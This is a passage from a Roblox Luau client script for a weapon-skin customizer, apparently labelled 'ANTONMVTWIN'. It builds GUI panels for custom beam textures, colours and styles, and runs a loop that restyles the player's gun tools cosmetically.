cbClose.Size = UDim2.fromOffset(24, 24)
cbClose.BackgroundColor3 = PALETTE.Turquoise
cbClose.Text = "×"
cbClose.TextColor3 = PALETTE.Teal
cbClose.Font = Enum.Font.GothamBold
cbClose.TextSize = 16
cbClose.BorderSizePixel = 0
cbClose.ZIndex = 33
Instance.new("UICorner", cbClose).CornerRadius = UDim.new(1, 0)

local cbBody = Instance.new("Frame", customBeamPanel)
cbBody.Position = UDim2.fromOffset(12, 46)
cbBody.Size = UDim2.new(1, -24, 1, -56)
cbBody.BackgroundTransparency = 1
cbBody.ZIndex = 31

local cbLayout = Instance.new("UIListLayout", cbBody)
cbLayout.Padding = UDim.new(0, 6)
cbLayout.SortOrder = Enum.SortOrder.LayoutOrder

local function makeInputRow(labelText, defaultText, order)
	local row = Instance.new("Frame", cbBody)
	row.Size = UDim2.new(1, 0, 0, 28)
	row.BackgroundTransparency = 1
	row.LayoutOrder = order
	row.ZIndex = 32

	local lbl = Instance.new("TextLabel", row)
	lbl.Size = UDim2.new(0.42, 0, 1, 0)
	lbl.BackgroundTransparency = 1
	lbl.Text = labelText
	lbl.TextColor3 = PALETTE.White
	lbl.Font = Enum.Font.GothamBold
	lbl.TextSize = 11
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.ZIndex = 32

	local box = Instance.new("TextBox", row)
	box.Position = UDim2.new(0.44, 0, 0, 0)
	box.Size = UDim2.new(0.56, 0, 1, 0)
	box.BackgroundColor3 = PALETTE.White
	box.BorderSizePixel = 0
	box.Text = defaultText
	box.TextColor3 = PALETTE.Teal
	box.Font = Enum.Font.GothamBold
	box.TextSize = 11
	box.ZIndex = 32
	Instance.new("UICorner", box).CornerRadius = UDim.new(0, 10)
	return box
end

local texIdBox = makeInputRow("TEXTURE ID:", "", 1)
local widthBox = makeInputRow("WIDTH:", "0.25", 2)
local curveBox = makeInputRow("CURVE:", "0", 3)
local speedBox = makeInputRow("SPEED:", "1", 4)

local colorRow = Instance.new("Frame", cbBody)
colorRow.Size = UDim2.new(1, 0, 0, 32)
colorRow.BackgroundTransparency = 1
colorRow.LayoutOrder = 5
colorRow.ZIndex = 32

local colorTitle = Instance.new("TextLabel", colorRow)
colorTitle.Size = UDim2.new(0.42, 0, 1, 0)
colorTitle.BackgroundTransparency = 1
colorTitle.Text = "BEAM COLOR:"
colorTitle.TextColor3 = PALETTE.White
colorTitle.Font = Enum.Font.GothamBold
colorTitle.TextSize = 11
colorTitle.TextXAlignment = Enum.TextXAlignment.Left
colorTitle.ZIndex = 32

local swatchesHolder = Instance.new("Frame", colorRow)
swatchesHolder.Position = UDim2.new(0.44, 0, 0, 2)
swatchesHolder.Size = UDim2.new(0.56, 0, 1, -4)
swatchesHolder.BackgroundTransparency = 1
swatchesHolder.ZIndex = 32

local swatchesLayout = Instance.new("UIListLayout", swatchesHolder)
swatchesLayout.FillDirection = Enum.FillDirection.Horizontal
swatchesLayout.Padding = UDim.new(0, 6)
swatchesLayout.VerticalAlignment = Enum.VerticalAlignment.Center

local presetColors = {
	PALETTE.Turquoise,
	PALETTE.Teal,
	PALETTE.White,
	PALETTE.BrightTurquoise
}

local selectedBeamColor = PALETTE.Turquoise
local beamPreviewBar

for _, col in ipairs(presetColors) do
	local sw = Instance.new("TextButton", swatchesHolder)
	sw.Size = UDim2.fromOffset(24, 24)
	sw.BackgroundColor3 = col
	sw.Text = ""
	sw.BorderSizePixel = 0
	sw.ZIndex = 33
	Instance.new("UICorner", sw).CornerRadius = UDim.new(1, 0)
	local sStroke = Instance.new("UIStroke", sw)
	sStroke.Color = PALETTE.White
	sStroke.Thickness = 1.5

	sw.MouseButton1Click:Connect(function()
		playClickSound()
		selectedBeamColor = col
		if beamPreviewBar then
			beamPreviewBar.BackgroundColor3 = col
		end
	end)
end

local previewBox = Instance.new("Frame", cbBody)
previewBox.Size = UDim2.new(1, 0, 0, 48)
previewBox.BackgroundColor3 = PALETTE.DeepTeal
previewBox.BorderSizePixel = 0
previewBox.LayoutOrder = 6
previewBox.ZIndex = 32
Instance.new("UICorner", previewBox).CornerRadius = UDim.new(0, 12)

beamPreviewBar = Instance.new("ImageLabel", previewBox)
beamPreviewBar.AnchorPoint = Vector2.new(0.5, 0.5)
beamPreviewBar.Position = UDim2.fromScale(0.5, 0.5)
beamPreviewBar.Size = UDim2.new(0.88, 0, 0, 10)
beamPreviewBar.BackgroundColor3 = selectedBeamColor
beamPreviewBar.BorderSizePixel = 0
beamPreviewBar.ZIndex = 33
Instance.new("UICorner", beamPreviewBar).CornerRadius = UDim.new(1, 0)

local cbActions = Instance.new("Frame", cbBody)
cbActions.Size = UDim2.new(1, 0, 0, 34)
cbActions.BackgroundTransparency = 1
cbActions.LayoutOrder = 7
cbActions.ZIndex = 32

local applyCustomBeamBtn = Instance.new("TextButton", cbActions)
applyCustomBeamBtn.Size = UDim2.new(0.64, -3, 1, 0)
applyCustomBeamBtn.BackgroundColor3 = PALETTE.Turquoise
applyCustomBeamBtn.Text = "APPLY TO HANDLER"
applyCustomBeamBtn.TextColor3 = PALETTE.Teal
applyCustomBeamBtn.Font = Enum.Font.GothamBold
applyCustomBeamBtn.TextSize = 11
applyCustomBeamBtn.BorderSizePixel = 0
applyCustomBeamBtn.ZIndex = 33
Instance.new("UICorner", applyCustomBeamBtn).CornerRadius = UDim.new(1, 0)

local resetCustomBeamBtn = Instance.new("TextButton", cbActions)
resetCustomBeamBtn.Position = UDim2.new(0.64, 3, 0, 0)
resetCustomBeamBtn.Size = UDim2.new(0.36, -3, 1, 0)
resetCustomBeamBtn.BackgroundColor3 = PALETTE.White
resetCustomBeamBtn.Text = "CLEAR"
resetCustomBeamBtn.TextColor3 = PALETTE.Teal
resetCustomBeamBtn.Font = Enum.Font.GothamBold
resetCustomBeamBtn.TextSize = 11
resetCustomBeamBtn.BorderSizePixel = 0
resetCustomBeamBtn.ZIndex = 33
Instance.new("UICorner", resetCustomBeamBtn).CornerRadius = UDim.new(1, 0)

applyCustomBeamToTarget = function(target)
	if not target or not customBeamOverride.enabled then return end
	local cleanId = string.gsub(customBeamOverride.textureId or "", "%D", "")
	local asset = cleanId ~= "" and ("rbxassetid://" .. cleanId) or nil
	local seq = ColorSequence.new(customBeamOverride.color)

	for _, desc in ipairs(target:GetDescendants()) do
		if isDecorationPart(desc) then continue end

		if asset then
			if desc:IsA("MeshPart") then
				saveOriginal(desc, "TextureID")
				pcall(function() desc.TextureID = asset end)
			elseif desc:IsA("SpecialMesh") then
				saveOriginal(desc, "TextureId")
				pcall(function() desc.TextureId = asset end)
			elseif desc:IsA("Decal") or desc:IsA("Texture") then
				saveOriginal(desc, "Texture")
				pcall(function() desc.Texture = asset end)
			end
		end

		if desc:IsA("Beam") then
			saveOriginal(desc, "Color")
			saveOriginal(desc, "Width0")
			saveOriginal(desc, "Width1")
			saveOriginal(desc, "CurveSize0")
			saveOriginal(desc, "CurveSize1")
			saveOriginal(desc, "TextureSpeed")
			saveOriginal(desc, "Enabled")
			pcall(function()
				desc.Color = seq
				desc.Width0 = customBeamOverride.width
				desc.Width1 = customBeamOverride.width
				desc.CurveSize0 = customBeamOverride.curve
				desc.CurveSize1 = customBeamOverride.curve
				desc.TextureSpeed = customBeamOverride.speed
				desc.Enabled = true
				if asset then
					saveOriginal(desc, "Texture")
					desc.Texture = asset
				end
			end)
		end
	end
end

applyCustomBeamBtn.MouseButton1Click:Connect(function()
	playClickSound()
	customBeamOverride.enabled = true
	customBeamOverride.textureId = texIdBox.Text
	customBeamOverride.color = selectedBeamColor
	customBeamOverride.width = tonumber(widthBox.Text) or 0.25
	customBeamOverride.curve = tonumber(curveBox.Text) or 0
	customBeamOverride.speed = tonumber(speedBox.Text) or 1

	local cleanId = string.gsub(customBeamOverride.textureId, "%D", "")
	beamPreviewBar.Image = cleanId ~= "" and ("rbxassetid://" .. cleanId) or ""
	beamPreviewBar.BackgroundColor3 = selectedBeamColor

	local activeSource = findActiveWeaponSource()
	if activeSource then
		applyCustomBeamToTarget(activeSource)
	end
	if refreshPreview then
		refreshPreview()
	end
	status.Text = "Custom Beam & Texture applied"
end)

resetCustomBeamBtn.MouseButton1Click:Connect(function()
	playClickSound()
	customBeamOverride.enabled = false
	customBeamOverride.textureId = ""
	texIdBox.Text = ""
	beamPreviewBar.Image = ""
	beamPreviewBar.BackgroundColor3 = PALETTE.Turquoise
	applyCurrentStyle()
	status.Text = "Custom Beam cleared"
end)

openBeamPanelBtn.MouseButton1Click:Connect(function()
	playClickSound()
	customBeamPanel.Visible = not customBeamPanel.Visible
end)

cbClose.MouseButton1Click:Connect(function()
	playClickSound()
	customBeamPanel.Visible = false
end)

--========================================================
-- STYLE SELECTION
--========================================================

local styleButtons = {}
local activeCategory = "MATRIX"

local function updateSelection()
	for style, button in pairs(styleButtons) do
		local baseCol = button:GetAttribute("BaseColor") or PALETTE.White
		if style == currentStyle then
			button.BackgroundColor3 = PALETTE.Turquoise
			button.TextColor3 = PALETTE.White
		else
			button.BackgroundColor3 = baseCol
			button.TextColor3 = PALETTE.Teal
		end
	end
end

local function selectStyle(style)
	if style ~= "Normal" and not TEXTURES[style] then
		return
	end

	activeDmelsSkinOverride = nil
	champulseShotCounter = 0
	currentStyle = style

	applyCurrentStyle()
	updateSelection()

	if style == "Damel's Scope" and openDmelsPanel then
		openDmelsPanel()
	end

	status.Text = style == "Normal"
		and "Original properties restored"
		or "Applied: " .. style
end

normalButton.MouseButton1Click:Connect(function()
	playClickSound()
	selectStyle("Normal")
end)

toggleButton.MouseButton1Click:Connect(function()
	playClickSound()
	customizerEnabled = not customizerEnabled
	toggleButton.Text = customizerEnabled and "CUSTOMIZER: ON" or "CUSTOMIZER: OFF"

	if customizerEnabled then
		applyCurrentStyle()
		status.Text = "Customizer enabled"
	else
		activeDmelsSkinOverride = nil
		champulseShotCounter = 0
		restoreShotSounds()
		restoreAll()
		status.Text = "Original properties restored"
	end
end)

local function clearStyleButtons()
	for _, button in pairs(styleButtons) do
		button:Destroy()
	end
	table.clear(styleButtons)
end

local function showCategory(category)
	activeCategory = category

	for name, button in pairs(tabButtons) do
		button.BackgroundTransparency = name == category and 0 or 0.35
	end

	scroll.ScrollBarImageColor3 = PALETTE.Turquoise
	clearStyleButtons()

	local styleCount = 0
	for index, entry in ipairs(CATEGORIES[category]) do
		if type(entry) == "string" then
			styleCount += 1
			local cycleColor = buttonCycle[((styleCount - 1) % #buttonCycle) + 1]
			local button = makeButton(entry, scroll, 25, cycleColor, 14)
			button:SetAttribute("BaseColor", cycleColor)
			button.LayoutOrder = index
			styleButtons[entry] = button

			button.MouseButton1Click:Connect(function()
				playClickSound()
				selectStyle(entry)
			end)
		end
	end

	search.Text = ""
	updateSelection()
end

for _, def in ipairs(tabDefinitions) do
	local button = tabButtons[def.key]
	if button then
		button.MouseButton1Click:Connect(function()
			playClickSound()
			showCategory(def.key)
		end)
	end
end

search:GetPropertyChangedSignal("Text"):Connect(function()
	local query = string.lower(search.Text)
	local hasQuery = query ~= ""

	for style, button in pairs(styleButtons) do
		button.Visible = not hasQuery or string.find(string.lower(style), query, 1, true) ~= nil
	end
end)

showCategory("MATRIX")

--========================================================
-- STARBORN FONT, POP-UP ANIMATION & DRAGGING
--========================================================

local function changePanelFont(object)
	if not myfont then return end
	if object:IsA("TextLabel") or object:IsA("TextButton") or object:IsA("TextBox") then
		pcall(function() object.FontFace = myfont end)
	end
end

for _, object in ipairs(main:GetDescendants()) do changePanelFont(object) end
main.DescendantAdded:Connect(changePanelFont)

local isPopupAnimating = false

local function openMainPopup()
	if isPopupAnimating then return end
	isPopupAnimating = true

	playWinkSound()
	openButton.Visible = false
	main.Visible = true
	mainScale.Scale = 0.15
	refreshPreview()

	local tween = TweenService:Create(
		mainScale,
		TweenInfo.new(0.28, Enum.EasingStyle.Back, Enum.EasingDirection.Out),
		{Scale = 1}
	)
	tween:Play()
	tween.Completed:Connect(function()
		isPopupAnimating = false
	end)
end

local function closeMainPopup()
	if isPopupAnimating then return end
	isPopupAnimating = true

	playClickSound()
	customBeamPanel.Visible = false
	local tween = TweenService:Create(
		mainScale,
		TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.In),
		{Scale = 0.15}
	)
	tween:Play()
	tween.Completed:Connect(function()
		main.Visible = false
		openButton.Position = UDim2.new(0.5, 0, 0.5, 0)
		openButton.Visible = true
		isPopupAnimating = false
	end)
end

openButton.Activated:Connect(openMainPopup)
closeButton.MouseButton1Click:Connect(closeMainPopup)

local function makeDraggable(dragObject, moveObject)
	local dragging, dragStart, startPosition
	dragObject.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			dragStart = input.Position
			startPosition = moveObject.Position
		end
	end)
	UIS.InputChanged:Connect(function(input)
		if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
			local delta = input.Position - dragStart
			moveObject.Position = UDim2.new(startPosition.X.Scale, startPosition.X.Offset + delta.X, startPosition.Y.Scale, startPosition.Y.Offset + delta.Y)
		end
	end)
	UIS.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = false
		end
	end)
end

makeDraggable(header, main)
makeDraggable(openButton, openButton)
makeDraggable(cbHeader, customBeamPanel)

refreshPreview()

--========================================================
-- AUTOMATIC UPDATE LOOP
--========================================================

task.spawn(function()
	while task.wait(2) do
		if not safeAntiLoggerCheck() then break end
		if not verifyIntegrity() then break end

		if customizerEnabled and currentStyle ~= "Normal" then
			local character = player.Character
			if character then
				for _, object in ipairs(character:GetChildren()) do
					if isGun(object) then
						syncAudioState(object)
						if currentStyle == "Damel's Scope" and activeDmelsSkinOverride then
							applyDmelsOverrideToTarget(object)
						elseif isBackpackIconStyle(currentStyle) then
							syncToolIconImmediately(object)
						else
							applyToTool(object)
						end
					end
				end
			end

			local backpack = player:FindFirstChild("Backpack")
			if backpack then
				for _, object in ipairs(backpack:GetChildren()) do
					if isGun(object) then
						syncAudioState(object)
						if currentStyle == "Damel's Scope" and activeDmelsSkinOverride then
							applyDmelsOverrideToTarget(object)
						elseif isBackpackIconStyle(currentStyle) then
							syncToolIconImmediately(object)
						else
							applyToTool(object)
						end
					end
				end
			end

			local display = findNearestDisplay()
			if display then
				if currentStyle == "Damel's Scope" and activeDmelsSkinOverride then
					applyDmelsOverrideToTarget(display)
				else
					syncAudioState(display)
					applyToContainer(display)
					if currentStyle == "CrimsonScope" then
						applyCrimsonBeam(display)
						applyCrimsonSounds(display)
					end
				end
			end
		end
	end
end)

print("[ANTONMVTWIN] Full Recolor Scope + Frostbite loaded successfully.")
